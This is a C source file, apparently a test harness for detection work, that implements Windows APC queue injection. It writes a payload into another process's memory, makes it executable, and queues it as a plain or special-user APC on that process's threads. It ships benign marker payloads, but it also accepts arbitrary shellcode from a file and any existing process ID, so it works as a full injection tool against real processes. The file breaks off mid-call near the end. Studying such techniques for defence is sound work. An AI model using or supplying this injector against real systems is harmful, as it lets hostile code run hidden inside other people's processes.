/*
 * Technique 3: APC queue injection
 *
 *   normal:  OpenProcess -> VirtualAllocEx -> WriteProcessMemory
 *            -> (VirtualProtectEx RW -> RX) -> QueueUserAPC on an alertable thread
 *   special: same staging -> NtQueueApcThreadEx2(SPECIAL_USER_APC)
 *            (fallback QueueUserAPC2) -> runs on return to user mode without an
 *            alertable wait.
 *
 * No remote thread is created; the APC executes on an existing target thread.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for APC execution / verification (default 5000)
 *   --mode normal|special queue plain user APC (default) or special-user APC
 *   --special             shorthand for --mode special
 *   --thread-id <tid>     queue only on the specified target thread
 *   --rwx                 allocate PAGE_EXECUTE_READWRITE (default: RW -> RX)
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: sleep|alertable
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: sleep for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#ifndef QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC
#define QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC 0x00000001
#endif

#ifndef THREAD_ENTRY_SUSPENDED
#define THREAD_ENTRY_SUSPENDED 0x00000001
#endif

#define THREAD_IS_TERMINATED_CLASS 20
#define THREAD_SUSPEND_COUNT_CLASS 35

typedef NTSTATUS (NTAPI *pNtQueryInformationThread)(
    HANDLE ThreadHandle,
    ULONG ThreadInformationClass,
    PVOID ThreadInformation,
    ULONG ThreadInformationLength,
    PULONG ReturnLength);

typedef NTSTATUS (NTAPI *pNtQueueApcThreadEx2)(
    HANDLE ThreadHandle,
    HANDLE ReserveHandle,
    ULONG ApcFlags,
    PVOID ApcRoutine,
    PVOID ApcArgument1,
    PVOID ApcArgument2,
    PVOID ApcArgument3);

typedef BOOL (WINAPI *pQueueUserAPC2)(
    PAPCFUNC ApcRoutine,
    HANDLE Thread,
    ULONG_PTR Data,
    ULONG Flags);

typedef enum {
    APC_MODE_NORMAL = 0,
    APC_MODE_SPECIAL = 1
} ApcMode;

typedef enum {
    VICTIM_MODE_SLEEP = 0,
    VICTIM_MODE_ALERTABLE = 1
} VictimMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

typedef struct {
    HANDLE *handles;
    DWORD  *tids;
    int     count;
    int     cap;
} ThreadSet;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";
static pNtQueryInformationThread g_pNtQueryInformationThread = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--mode normal|special] [--special] [--thread-id TID] [--rwx]\n"
        "       %*s [--victim-mode sleep|alertable] [--keep-victim]\n"
        "\n"
        "preconditions:\n"
        "  plain (--mode normal): target thread must enter an alertable wait.\n"
        "  special (--mode special): Windows 11/Server 2022+, non-suspended target\n"
        "    thread that returns to user mode (no alertable wait required).\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode alertable loops SleepEx(..., TRUE);\n"
        "  --victim-mode sleep loops in 50 ms Sleep slices.\n"
        "  Spawned victims default to alertable for normal mode and sleep for special mode.\n"
        "real target selection:\n"
        "  --pid PID [--thread-id TID]; terminated/suspended threads are filtered,\n"
        "  but alertability cannot be proven remotely. Verifiable payloads fail on\n"
        "  --timeout if the precondition is missing; use --thread-id for a known\n"
        "  alertable/returning thread.\n"
        "cleanup:\n"
        "  APC returns to the ntdll dispatcher, leaving thread state intact; the\n"
        "  remote buffer is freed only when no queued APC can still reference it.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    return mode == VICTIM_MODE_ALERTABLE ? L"alertable" : L"sleep";
}

static void drain_output(HANDLE h, char *buf, size_t cap, size_t *len)
{
    for (;;) {
        DWORD avail = 0;
        DWORD rd = 0;
        DWORD want;
        if (!h || !PeekNamedPipe(h, NULL, 0, NULL, &avail, NULL) || avail == 0) {
            break;
        }
        want = (DWORD)(cap - 1 - *len);
        if (want == 0) {
            break;
        }
        if (want > avail) {
            want = avail;
        }
        if (!ReadFile(h, buf + *len, want, &rd, NULL) || rd == 0) {
            break;
        }
        *len += rd;
    }
    if (buf && cap > 0) {
        buf[*len < cap ? *len : cap - 1] = '\0';
    }
}

static BOOL wait_for_output(HANDLE h, const char *needle, DWORD timeout_ms,
                            char *buf, size_t cap, size_t *len)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
    for (;;) {
        drain_output(h, buf, cap, len);
        if (strstr(buf, needle) != NULL) {
            return TRUE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(20);
    }
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi,
                         HANDLE *stdout_read_out)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    SECURITY_ATTRIBUTES sa;
    HANDLE h_in  = NULL;
    HANDLE h_out_r = NULL;
    HANDLE h_out_w = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    ZeroMemory(&sa, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    if (!CreatePipe(&h_out_r, &h_out_w, &sa, 0)) {
        fprintf(stderr, "[-] CreatePipe(victim stdout) failed (error %lu)\n", GetLastError());
        return FALSE;
    }
    SetHandleInformation(h_out_r, HANDLE_FLAG_INHERIT, 0);

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out_w != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out_w;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)    CloseHandle(h_in);
    if (h_out_w) CloseHandle(h_out_w);
    if (h_err)   CloseHandle(h_err);
    if (ok) {
        if (stdout_read_out) {
            *stdout_read_out = h_out_r;
        } else {
            CloseHandle(h_out_r);
        }
    } else {
        CloseHandle(h_out_r);
    }

    return ok;
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;

    if (mode == VICTIM_MODE_ALERTABLE) {
        /* SleepEx(TRUE) drains plain user APCs as soon as they are queued. */
        for (;;) {
            ULONGLONG now = GetTickCount64();
            ULONGLONG left;
            DWORD slice;
            if (now >= deadline) {
                break;
            }
            left = deadline - now;
            slice = left > 0x7fffffffULL ? 0x7fffffffUL : (DWORD)left;
            SleepEx(slice, TRUE);
        }
    } else {
        /* Short non-alertable sleeps give a target thread periodic returns to
         * user mode, which is where special-user APCs are delivered. */
        for (;;) {
            ULONGLONG now = GetTickCount64();
            ULONGLONG left;
            DWORD slice;
            if (now >= deadline) {
                break;
            }
            left = deadline - now;
            slice = left > 50 ? 50 : (DWORD)left;
            Sleep(slice);
        }
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static void free_thread_set(ThreadSet *ts)
{
    int i;
    for (i = 0; i < ts->count; i++) {
        if (ts->handles[i]) {
            CloseHandle(ts->handles[i]);
        }
    }
    free(ts->handles);
    free(ts->tids);
    ZeroMemory(ts, sizeof(*ts));
}

static BOOL query_thread_ulong(HANDLE h_thread, ULONG info_class, ULONG *value_out)
{
    ULONG value = 0;
    NTSTATUS status;

    if (!g_pNtQueryInformationThread) {
        return FALSE;
    }
    status = g_pNtQueryInformationThread(h_thread, info_class,
                                         &value, sizeof(value), NULL);
    if (!NT_SUCCESS(status)) {
        return FALSE;
    }
    *value_out = value;
    return TRUE;
}

static BOOL add_thread(ThreadSet *ts, DWORD tid)
{
    HANDLE h;
    HANDLE *new_handles;
    DWORD *new_tids;
    ULONG terminated = 0;
    ULONG suspend_count = 0;

    /* QueueUserAPC / NtQueueApcThreadEx2 need THREAD_SET_CONTEXT. Ask for
     * query access for precondition validation/diagnostics, but fall back to
     * the minimal right. */
    h = OpenThread(THREAD_SET_CONTEXT | THREAD_QUERY_INFORMATION, FALSE, tid);
    if (!h) {
        h = OpenThread(THREAD_SET_CONTEXT, FALSE, tid);
    }
    if (!h) {
        fprintf(stderr, "[-] OpenThread(%lu) failed (error %lu)\n",
                (unsigned long)tid, GetLastError());
        return FALSE;
    }

    /* Precondition validation: a terminated or suspended thread cannot run a
     * user APC. Query failures are treated as unknown (best effort). Rejected
     * threads are skipped during enumeration; explicit --thread-id failures
     * are reported by the caller. */
    if (query_thread_ulong(h, THREAD_IS_TERMINATED_CLASS, &terminated) &&
        terminated != 0) {
        CloseHandle(h);
        return FALSE;
    }
    if (query_thread_ulong(h, THREAD_SUSPEND_COUNT_CLASS, &suspend_count) &&
        suspend_count != 0) {
        CloseHandle(h);
        return FALSE;
    }

    if (ts->count == ts->cap) {
        int new_cap = ts->cap == 0 ? 8 : ts->cap * 2;
        new_handles = (HANDLE *)realloc(ts->handles, (size_t)new_cap * sizeof(HANDLE));
        if (!new_handles) {
            CloseHandle(h);
            return FALSE;
        }
        ts->handles = new_handles;
        new_tids = (DWORD *)realloc(ts->tids, (size_t)new_cap * sizeof(DWORD));
        if (!new_tids) {
            CloseHandle(h);
            return FALSE;
        }
        ts->tids = new_tids;
        ts->cap = new_cap;
    }

    ts->handles[ts->count] = h;
    ts->tids[ts->count] = tid;
    ts->count++;
    return TRUE;
}

static int collect_process_threads(DWORD pid, ThreadSet *ts)
{
    HANDLE snap;
    THREADENTRY32 te;
    BOOL more;

    snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] CreateToolhelp32Snapshot failed (error %lu)\n", GetLastError());
        return 0;
    }

    ZeroMemory(&te, sizeof(te));
    te.dwSize = sizeof(te);
    more = Thread32First(snap, &te);
    while (more) {
        if (te.th32OwnerProcessID == pid && !(te.dwFlags & THREAD_ENTRY_SUSPENDED)) {
            add_thread(ts, te.th32ThreadID);
        }
        more = Thread32Next(snap, &te);
    }
    CloseHandle(snap);
    return ts->count;
}

static BOOL queue_one_thread(HANDLE h_thread,
                             LPVOID target,
                             ApcMode mode,
                             pNtQueueApcThreadEx2 pNtQueueEx2,
                             pQueueUserAPC2 pQueue2,
                             const char **api_used,
                             NTSTATUS *status_out,
                             DWORD *error_out)
{
    *api_used = NULL;
    *status_out = 0;
    *error_out = 0;

    if (mode == APC_MODE_NORMAL) {
        if (!QueueUserAPC((PAPCFUNC)target, h_thread, 0)) {
            *error_out = GetLastError();
            return FALSE;
        }
        *api_used = "QueueUserAPC";
        return TRUE;
    }

    if (pNtQueueEx2) {
        NTSTATUS st = pNtQueueEx2(h_thread, NULL,
                                  QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC,
                                  target, NULL, NULL, NULL);
        if (NT_SUCCESS(st)) {
            *api_used = "NtQueueApcThreadEx2(SPECIAL_USER_APC)";
            return TRUE;
        }
        *status_out = st;
        if (!pQueue2) {
            return FALSE;
        }
    }

    if (pQueue2) {
        if (!pQueue2((PAPCFUNC)target, h_thread, 0,
                     QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC)) {
            *error_out = GetLastError();
            return FALSE;
        }
        *api_used = "QueueUserAPC2(SPECIAL_USER_APC)";
        return TRUE;
    }

    return FALSE;
}

static BOOL build_temp_file_path(WCHAR *path, size_t cch, DWORD pid)
{
    WCHAR temp_dir[MAX_PATH + 1];
    DWORD n = GetTempPathW(MAX_PATH, temp_dir);
    if (n == 0 || n >= MAX_PATH) {
        return FALSE;
    }
    swprintf(path, cch, L"%ls%lu.txt", temp_dir, (unsigned long)pid);
    return TRUE;
}

static BOOL wait_for_temp_file(DWORD pid, DWORD timeout_ms)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)timeout_ms;
    WCHAR path[MAX_PATH + 64];

    if (!build_temp_file_path(path, sizeof(path) / sizeof(path[0]), pid)) {
        return FALSE;
    }
    for (;;) {
        if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
            return TRUE;
        }
        if (GetTickCount64() >= deadline) {
            return FALSE;
        }
        Sleep(50);
    }
}

int main(int argc, char **argv)
{
    DWORD target_pid    = 0;
    DWORD target_tid    = 0;
    DWORD victim_wait   = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms    = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int use_rwx = 0;
    int keep_victim = 0;
    int victim_mode_arg = 0;
    int victim_mode_set = 0;
    ApcMode apc_mode = APC_MODE_NORMAL;
    VictimMode victim_mode = VICTIM_MODE_ALERTABLE;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;

    HANDLE h_proc = NULL;
    HANDLE h_victim_out = NULL;
    LPVOID remote_buf = NULL;
    SIZE_T written = 0;
    DWORD old_protect = 0;
    ThreadSet threads;
    int queued_count = 0;
    const char *api_used = NULL;
    int safe_to_free = FALSE;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD wait_res;
    int rc = 1;
    int i;

    pNtQueueApcThreadEx2 pNtQueueEx2 = NULL;
    pQueueUserAPC2 pQueue2 = NULL;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&threads, sizeof(threads));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode_arg = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "alertable") == 0) {
                victim_mode = VICTIM_MODE_ALERTABLE;
            } else if (strcmp(m, "sleep") == 0) {
                victim_mode = VICTIM_MODE_SLEEP;
            } else {
                fprintf(stderr, "[-] unknown victim mode '%s' (try sleep, alertable)\n", m);
                return 2;
            }
            victim_mode_set = 1;
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--thread-id") == 0 && i + 1 < argc) {
            target_tid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--mode") == 0 && i + 1 < argc) {
            const char *m = argv[++i];
            if (strcmp(m, "normal") == 0) {
                apc_mode = APC_MODE_NORMAL;
            } else if (strcmp(m, "special") == 0) {
                apc_mode = APC_MODE_SPECIAL;
            } else {
                fprintf(stderr, "[-] unknown APC mode '%s' (try normal, special)\n", m);
                return 2;
            }
        } else if (strcmp(argv[i], "--special") == 0) {
            apc_mode = APC_MODE_SPECIAL;
        } else if (strcmp(argv[i], "--rwx") == 0) {
            use_rwx = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (!victim_mode_set) {
        /* Plain QueueUserAPC needs an alertable wait; special-user APC needs a
         * thread that returns to user mode (short Sleep slices). */
        victim_mode = apc_mode == APC_MODE_SPECIAL
                          ? VICTIM_MODE_SLEEP
                          : VICTIM_MODE_ALERTABLE;
    }

    if (victim_mode_arg) {
        return run_victim(victim_wait, victim_mode);
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] Technique 3: APC queue injection (%s)\n",
           apc_mode == APC_MODE_SPECIAL ? "special-user APC" : "plain user APC");

    {
        HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
        if (h_ntdll) {
            g_pNtQueryInformationThread =
                (pNtQueryInformationThread)(void *)GetProcAddress(h_ntdll, "NtQueryInformationThread");
        }
    }

    if (apc_mode == APC_MODE_SPECIAL) {
        printf("[*] required precondition: Windows 11/Server 2022+, non-suspended target "
               "thread that returns to user mode (no alertable wait needed)\n");
    } else {
        printf("[*] required precondition: target thread must enter an alertable wait "
               "(SleepEx/WaitForSingleObjectEx/...) for QueueUserAPC\n");
    }

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* Resolve special-user APC APIs for --mode special. */
    if (apc_mode == APC_MODE_SPECIAL) {
        HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
        HMODULE h_k32   = GetModuleHandleW(L"kernel32.dll");
        if (h_ntdll) {
            pNtQueueEx2 = (pNtQueueApcThreadEx2)(void *)GetProcAddress(h_ntdll, "NtQueueApcThreadEx2");
        }
        if (h_k32) {
            pQueue2 = (pQueueUserAPC2)(void *)GetProcAddress(h_k32, "QueueUserAPC2");
        }
        if (!pNtQueueEx2 && !pQueue2) {
            fprintf(stderr,
                    "[-] special-user APC unavailable (NtQueueApcThreadEx2/QueueUserAPC2 not found; "
                    "requires Windows 11 or Server 2022)\n");
            return 1;
        }
        printf("[+] special-user APC API: %s\n",
               pNtQueueEx2 ? "NtQueueApcThreadEx2" : "QueueUserAPC2");
    }

    /* Obtain a target PID. By default spawn our own benign victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi, &h_victim_out)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode == VICTIM_MODE_ALERTABLE ? L"alertable" : L"sleep");
        printf("[*] lab victim precondition: --victim-mode %ls (%s; test harness only, "
               "not guaranteed on real targets)\n",
               victim_mode_name(victim_mode),
               victim_mode == VICTIM_MODE_ALERTABLE
                   ? "loops SleepEx(..., TRUE)"
                   : "loops in 50 ms Sleep slices for user-mode returns");
        Sleep(100); /* let the victim finish loader initialization */
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; precondition must already exist in target "
               "threads (select with --thread-id TID)\n", (unsigned long)target_pid);
    }

    /* Remove any stale side-effect marker so verification cannot false-pass. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR stale[MAX_PATH + 64];
        if (build_temp_file_path(stale, sizeof(stale) / sizeof(stale[0]), target_pid)) {
            if (DeleteFileW(stale)) {
                printf("[*] removed pre-existing temp marker %ls\n", stale);
            }
        } else {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
    }

    /* 1. OpenProcess (note: PROCESS_CREATE_THREAD is not requested). */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_QUERY_INFORMATION | SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* 2. VirtualAllocEx */
    remote_buf = VirtualAllocEx(h_proc, NULL, sc_size,
                                MEM_COMMIT | MEM_RESERVE,
                                use_rwx ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
    if (!remote_buf) {
        fprintf(stderr, "[-] VirtualAllocEx failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    printf("[+] VirtualAllocEx: 0x%p (%lu bytes, %s)\n", remote_buf,
           (unsigned long)sc_size, use_rwx ? "RWX" : "RW");

    /* 3. WriteProcessMemory */
    if (!WriteProcessMemory(h_proc, remote_buf, sc, sc_size, &written) ||
        written != sc_size) {
        fprintf(stderr, "[-] WriteProcessMemory failed (error %lu, wrote %lu/%lu)\n",
                GetLastError(), (unsigned long)written, (unsigned long)sc_size);
        goto cleanup;
    }
    printf("[+] WriteProcessMemory: %lu/%lu bytes\n",
           (unsigned long)written, (unsigned long)sc_size);

    /* Optional RW -> RX transition. */
    if (!use_rwx) {
        if (!VirtualProtectEx(h_proc, remote_buf, sc_size,
                              PAGE_EXECUTE_READ, &old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        printf("[+] VirtualProtectEx: RW -> RX\n");
    }

    /* 4. Pick target thread(s), rejecting terminated/suspended threads. */
    if (target_tid != 0) {
        if (!add_thread(&threads, target_tid)) {
            fprintf(stderr,
                    "[-] target thread selection failed: tid=%lu is missing, terminated, "
                    "suspended, or not accessible\n", (unsigned long)target_tid);
            goto cleanup;
        }
        printf("[+] target thread: tid=%lu (validated non-terminated/non-suspended)\n",
               (unsigned long)target_tid);
    } else if (spawned) {
        if (!add_thread(&threads, pi.dwThreadId)) {
            goto cleanup;
        }
        printf("[+] target thread: tid=%lu (spawned victim main thread)\n",
               (unsigned long)pi.dwThreadId);
    } else {
        if (collect_process_threads(target_pid, &threads) == 0) {
            fprintf(stderr,
                    "[-] precondition not met: no usable non-suspended threads found in pid %lu\n",
                    (unsigned long)target_pid);
            goto cleanup;
        }
        printf("[+] target threads: %d non-suspended thread(s)\n", threads.count);
        printf("[*] remote alertability cannot be proven; verifiable payloads time out "
               "if no selected thread meets the precondition\n");
    }

    /* 5. Queue the APC on each selected thread. */
    for (i = 0; i < threads.count; i++) {
        const char *used = NULL;
        NTSTATUS st = 0;
        DWORD err = 0;
        if (queue_one_thread(threads.handles[i], remote_buf, apc_mode,
                             pNtQueueEx2, pQueue2, &used, &st, &err)) {
            queued_count++;
            printf("[+] queued APC: tid=%lu api=%s\n",
                   (unsigned long)threads.tids[i], used);
            if (!api_used) {
                api_used = used;
            }
        } else {
            if (err != 0) {
                fprintf(stderr, "[-] APC queue failed on tid=%lu (error %lu)\n",
                        (unsigned long)threads.tids[i], (unsigned long)err);
            } else {
                fprintf(stderr, "[-] APC queue failed on tid=%lu (status 0x%08lx)\n",
                        (unsigned long)threads.tids[i], (unsigned long)st);
            }
        }
    }
    if (queued_count == 0) {
        fprintf(stderr, "[-] no APC was queued\n");
        goto cleanup;
    }
    printf("[+] APC queued on %d thread(s) via %s\n", queued_count, api_used);

    /* 6. Wait for / verify the payload side effect. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR path[MAX_PATH + 64];
        if (wait_for_temp_file(target_pid, timeout_ms)) {
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target exited unexpectedly during create_temp_file "
                                "(exit code=%lu)\n", (unsigned long)process_code);
                goto cleanup;
            }
            if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid)) {
                wprintf(L"[+] verified temp file created: %ls\n", path);
            } else {
                printf("[+] verified temp file created for pid %lu\n",
                       (unsigned long)target_pid);
            }
            if (queued_count == 1) {
                /* The single queued APC must have run to create the file. */
                safe_to_free = TRUE;
            }
        } else {
            fprintf(stderr,
                    "[-] expected temp file not found for pid %lu within %lu ms "
                    "(precondition may be missing: plain APC needs an alertable thread; "
                    "special APC needs a thread returning to user mode; try --thread-id "
                    "or --mode special)\n",
                    (unsigned long)target_pid, (unsigned long)timeout_ms);
            goto cleanup;
        }
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        wait_res = WaitForSingleObject(h_proc, timeout_ms);
        if (wait_res == WAIT_TIMEOUT) {
            fprintf(stderr,
                    "[-] target did not execute the APC within %lu ms "
                    "(precondition may be missing: plain APC needs an alertable thread; "
                    "special APC needs a thread returning to user mode; try --thread-id "
                    "or --mode special)\n",
                    (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (wait_res != WAIT_OBJECT_0) {
            fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                    (unsigned long)wait_res, GetLastError());
            goto cleanup;
        }
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n", (unsigned long)process_code);
        if (process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42\n");
    } else {
        /* print_message or raw shellcode: no in-process artifact to poll.
         * Give the target thread time to dispatch the APC (spawned victims run
         * a cooperative loop, so a short window is enough). */
        DWORD settle = timeout_ms;
        if (spawned && settle > 500) {
            settle = 500;
        }
        printf("[*] waiting %lu ms for APC delivery\n", (unsigned long)settle);
        if (WaitForSingleObject(h_proc, settle) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited during wait, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running\n");
            if (spawned && queued_count == 1) {
                /* Spawned victim loop drains the APC within the wait window. */
                safe_to_free = TRUE;
            }
        }
        if (result_check && strcmp(result_check, "print_message") == 0) {
            char outbuf[4096];
            size_t outlen = 0;
            if (process_exited) {
                fprintf(stderr, "[-] target exited unexpectedly during print_message "
                                "(exit code=%lu)\n", (unsigned long)process_code);
                goto cleanup;
            }
            if (!spawned) {
                fprintf(stderr, "[-] print_message output is not observable on an existing "
                                "--pid target; use create_temp_file to verify\n");
                goto cleanup;
            }
            if (wait_for_output(h_victim_out, "MutaGen-ICE", timeout_ms,
